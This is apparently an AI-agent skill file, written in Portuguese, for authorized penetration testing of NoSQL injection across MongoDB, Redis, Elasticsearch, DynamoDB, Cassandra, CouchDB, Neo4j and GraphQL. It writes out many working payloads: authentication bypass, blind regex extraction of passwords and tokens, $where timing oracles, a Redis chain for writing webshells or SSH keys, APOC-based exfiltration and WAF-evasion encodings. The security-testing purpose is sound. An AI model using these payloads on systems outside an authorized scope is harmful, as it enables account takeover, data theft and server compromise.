---
name: nosql-injection
description: Injeção de operador e de estrutura em stores NoSQL - bypass de auth no MongoDB, extração cega por regex, SSJS via $where, e as superfícies próprias de Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB, Neo4j e resolvers GraphQL
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# NoSQL Injection

> Uso autorizado apenas. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Se o alvo não está no escopo, pare.

## Quando usar
Use quando a aplicação joga input do usuário dentro de uma query NoSQL e o engine
interpreta esse input de forma mais larga do que o dev imaginou. Aqui o jogo é outro em
relação a SQLi: não se trata de quebrar uma string com aspas, e sim de empurrar um
operador (`$gt`, `$regex`, `$where` do MongoDB) ou de injetar estrutura (enfiar um
sub-documento JSON onde o código esperava um escalar). MongoDB é o alvo que você mais vai
encontrar, mas não pare nele: Redis, Elasticsearch, DynamoDB, Cassandra, CouchDB e Neo4j
cada um tem sua própria superfície, e resolver GraphQL que repassa variável direto para
um filtro de backend é o vetor transversal que mais aparece na prática.

O gatilho mental é simples: todo endpoint de login, busca, filtro ou lookup que aceita um
corpo estruturado (JSON, form com colchetes) é candidato. Se o campo que deveria ser uma
string vira um objeto e o banco obedece, você tem injeção.

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``); confirme o alvo
  in-scope antes de disparar qualquer sonda.
- Sandbox de pé e proxy de evidência gravando cada par request/response verbatim.
- Perfil de ruído/budget acordado. Payload de DoS (ReDoS num `$regex` catastrófico, `$in`
  com milhares de entradas, loop infinito dentro de `$where`) só entra com autorização
  explícita; extração cega tem que ser limitada e reversível, nunca um varredor que
  derruba o banco.

## Procedimento
Antes de tudo, descubra o formato do input e se o operador sobrevive a viagem até o banco.
Endpoint que aceita `application/json` recebe objeto de operador direto, sem truque.
Endpoint que aceita `application/x-www-form-urlencoded` converte a notação de colchete
`username[$ne]=x` em `{username: {$ne: 'x'}}` em vários frameworks (Express com
`body-parser`/`qs`, PHP com arrays aninhados). Faça o fingerprint mandando JSON malformado
e notação de colchete, e vá atrás do erro que denuncia o engine: `MongoError`, `CastError`,
`ValidationError`, nome de collection ou de campo vazando num stack trace. A sonda que
fecha o diagnóstico é o operador: se `{"username": {"$gt": ""}, "password": {"$gt": ""}}`
muda a resposta ou passa pela autenticação, a injeção está confirmada e o resto é só
escalar impacto.

### MongoDB

O bypass de auth clássico contra `findOne({username, password})` casa o primeiro
documento onde os dois campos são não-nulos, que costuma ser a conta de admin criada
primeiro:

```json
{"username": {"$ne": null}, "password": {"$ne": null}}
```

Em form data o mesmo payload vira `username[$ne]=invalid&password[$ne]=invalid`. Vale ter
na manga as variações: `{"username": "admin", "password": {"$gt": ""}}` quando você já sabe
o usuário, `{"password": {"$regex": ".*"}}` para casar qualquer senha, e
`{"username": {"$in": ["admin","administrator","root","superuser"]}}` para varrer contas
privilegiadas comuns de uma vez. Quando o resultado não volta refletido mas é observável
(muda um booleano na resposta, dispara um redirect, altera o timing), extraia campo a campo
com `$regex` ancorado: `{"password": {"$regex": "^a"}}`, depois `^b`, e assim por diante.
Não varra linearmente os 94 caracteres imprimíveis; faça busca binária no espaço de
caracteres com classes (`^[a-m]`, depois estreita), e você sai de ~94 requests por
caractere para ~7. Isso funciona em qualquer campo string do documento: senha, token de
reset, API key, segredo de 2FA. Lembre de ancorar a extração: sem `^` o `$regex` casa
substring e você perde a posição. Cuidado também com caractere especial de regex no valor
alvo (`.`, `$`, `\`): escape antes de concluir que um caractere não existe.

JavaScript server-side (SSJS) é o caminho de maior impacto quando está habilitado. `$where`
vem desabilitado por default no MongoDB 7.0+, mas as versões 4.4 a 6.x só o depreciaram
deixando `javascriptEnabled` com default `true`, então instância pré-7.0 segue explorável a
menos que alguém tenha endurecido na mão:

```json
{"$where": "function(){return this.role == 'admin'}"}
{"$where": "function(){return this.username == 'admin' && sleep(2000)}"}
{"$where": "this.password.length > 10"}
```

No segundo payload, `sleep()` retorna undefined (falsy), então nenhum documento volta; o
que você mede é a latência como oráculo de timing, útil quando não há reflexo nem booleano.
`$function` e `$accumulator` (4.4+) rodam JS em agregação, mas têm que viver dentro de um
contexto de expressão (`$expr`, `$project`, `$addFields`, `$group`), o que os torna úteis
justamente quando `$where` foi filtrado na camada de query mas o pipeline de agregação
ainda é influenciável. Os stages `$match`, `$lookup`, `$project` e `$group` aceitam os
mesmos operadores de `find()`; o campeão de impacto é o `$lookup.from` controlado pelo
usuário, porque pivota a query para outra collection e exfiltra dado cross-tenant sem tocar
na collection original. Antes de gastar tempo com `$where`/`$function`, confirme o estado do
SSJS: `db.adminCommand({getParameter: 1, javascriptEnabled: 1})` em acesso white-box, ou um
par de probes de timing com e sem `sleep()` em black-box.

### Outros stores

**Redis.** Comando montado por concatenação (`f"SET {k} {v}"`, `redis.call('GET', user)`)
abre injeção de protocolo RESP via `\r\n`: `key\r\nSET backdoor attacker\r\nSET dummy`.
Em acesso direto com concatenação de Lua em `EVAL`, você injeta script inteiro. Procure
também `CONFIG SET dir`/`CONFIG SET dbfilename` seguido de `SAVE`, que é a cadeia clássica
de escrita de arquivo arbitrário (webshell, authorized_keys) quando o Redis roda sem
proteção e você alcança o comando.

**Elasticsearch.** `query_string`/`simple_query_string` aceitam sintaxe Lucene completa:
`q=*` traz todos os documentos, `q=role:admin` filtra por campo, `q=_exists_:password_hash`
é sonda de existência de campo sensível. Se você controla o `source` de um script Painless
dentro de um `_update` ou `script_score`, injete Painless arbitrário; em versões antigas com
scripting dinâmico ligado, isso já foi RCE. Tente também expandir o escopo do índice com
wildcard no path (`/_all/_search`, `/*/_search`) para furar separação por índice.

**DynamoDB / Cassandra.** PartiQL (DynamoDB) deixa expandir a query quando concatenado:
`WHERE username = 'x' OR '1'='1'`. CQL (Cassandra) tem cara de SQL e segue o padrão de SQLi
sempre que é concatenado em vez de bound via `session.prepare()`, mas sem `SLEEP` nem OOB
nativos: a detecção aqui é só booleana ou por erro, então use `' OR '1'='1' ALLOW FILTERING
--` e compare a contagem de linhas. `ALLOW FILTERING` é o detalhe que a maioria esquece,
sem ele o Cassandra recusa muitos predicados.

**CouchDB.** Selectors Mango em `_find` aceitam operador no formato MongoDB
(`{"selector": {"role": {"$regex": "^admin"}}}`), então toda a técnica de extração cega por
`$regex` se aplica igual. Se o input chega ao `views.<name>.map` de um design doc, o JS roda
server-side a cada query de view. Sonde ainda `_all_docs?include_docs=true` para dump cru e
cheque a configuração de "admin party" (CouchDB sem admin definido dá acesso administrativo a
qualquer um) antes de investir em payload fino.

**Neo4j.** Input concatenado em Cypher em vez de passado como `$param`
(`MATCH (u:User {name: '{name}'})`) abre injeção clássica:
`x'}) RETURN u UNION MATCH (u:User) RETURN u //`. Com procedures APOC habilitadas
(`dbms.security.procedures.unrestricted=apoc.*`), o impacto explode: `apoc.load.json`/
`apoc.load.jsonParams` dá SSRF e fetch externo (ótimo para exfiltrar via webhook controlado),
`apoc.cypher.run`/`apoc.cypher.doIt` dá execução dinâmica de Cypher, e em Community Edition
mal configurada dá para enumerar com `CALL dbms.security.listUsers()` e
`CALL db.labels()`/`CALL db.schema.visualization()` para mapear o grafo inteiro.

**GraphQL.** O resolver que repassa variável direto para um filtro NoSQL é o vetor
encadeado mais rentável. Se `$input` chega a `db.users.findOne(input)` sem sanitização,
mande `{"input": {"username": "admin", "password": {"$ne": ""}}}` e use a introspection
(`__schema`, `__type`) para enumerar quais input types aceitam objeto arbitrário ou campo do
tipo `JSON`/`Object` escalar, que são os que deixam passar operador. Campo scalar custom do
tipo `JSON` é red flag: ali você injeta estrutura à vontade.

### Bypasses

Coerção de tipo: `{"$gt": [""]}` força o parser por um ramo diferente, e misturar
string e objeto no mesmo request dispara branches distintos do validador. Encoding:
URL-encode dos colchetes (`username%5B%24ne%5D=x`) e, contra WAF na frente de backend que
parseia JSON, encode duplo (`%255B`, `%2524`). Operador alternativo quando `$ne` é filtrado:
`$nin`, `$exists:false`, `$type`, `$not` embrulhando outro operador, `$expr` carregando o
`$ne` por dentro de uma expressão de agregação. Manipulação de estrutura: chave com ponto
(`{"a.b":"c"}`) contra objeto aninhado (`{"a":{"b":"c"}}`) atingem code paths diferentes;
operador embrulhado em array contra objeto; e `$options:"i"` ampliando o match que um filtro
case-sensitive deixaria escapar. Prototype pollution entra aqui também: body JSON com
`__proto__`/`constructor.prototype` consumido por query builder pode poluir o objeto de
query e injetar operador indiretamente (veja a skill de prototype-pollution). E guarde:
Amazon DocumentDB engole payload MongoDB sem alteração, então tudo que funciona no Mongo
tende a funcionar lá.

### Fluxo e validação

Ordem de ataque na prática: mapeie os endpoints de login/search/filter/lookup; determine o
formato do input (JSON contra form com colchetes); dispare sondas de erro para fingerprint do
engine; tente injeção de operador contra o login; confirme o oráculo booleano; extraia dado
às cegas por `$regex` com busca binária; teste `$where` e timing nas versões antigas; sonde
os endpoints de agregação (`$lookup`, `$function`); cubra os stores não-MongoDB; e feche com
os resolvers GraphQL usando introspection para achar os input types permissivos.

Para validar de verdade: demonstre o bypass de auth (login passa para a primeira conta ou
para uma conta arbitrária que você escolheu), extraia um segredo verificável (hash de senha,
reset token, API key) por `$regex`, mostre no mínimo dois operadores distintos funcionando
para matar a hipótese de coincidência, e entregue o antes/depois (request normal 401 contra
request injetado 200). Para `$where`, anexe o diferencial de timing com e sem `sleep()`,
repetido para descartar jitter de rede. Descarte como falso positivo: o query builder que
converte o input para string antes de montar a query (Mongoose em modo `strict` com schema
tipado), a sanitização que remove chave de operador (`express-mongo-sanitize` e similares), o
endpoint que casta `password` para string e faz o operador virar o literal `[object Object]`,
e a diferença de resposta que vem de erro de validação e não da execução real do operador.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy, com o request normal (401) e o injetado (200)
  lado a lado,
- o segredo extraído por `$regex` ou o diferencial de timing medido do `$where`, mais no
  mínimo dois operadores distintos funcionando,
- PoC mínimo com os passos exatos de reprodução.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP e
evidência vinculada. Só entra como achado o operador que de fato executa no engine, nunca a
anomalia de validação que apenas parece injeção.
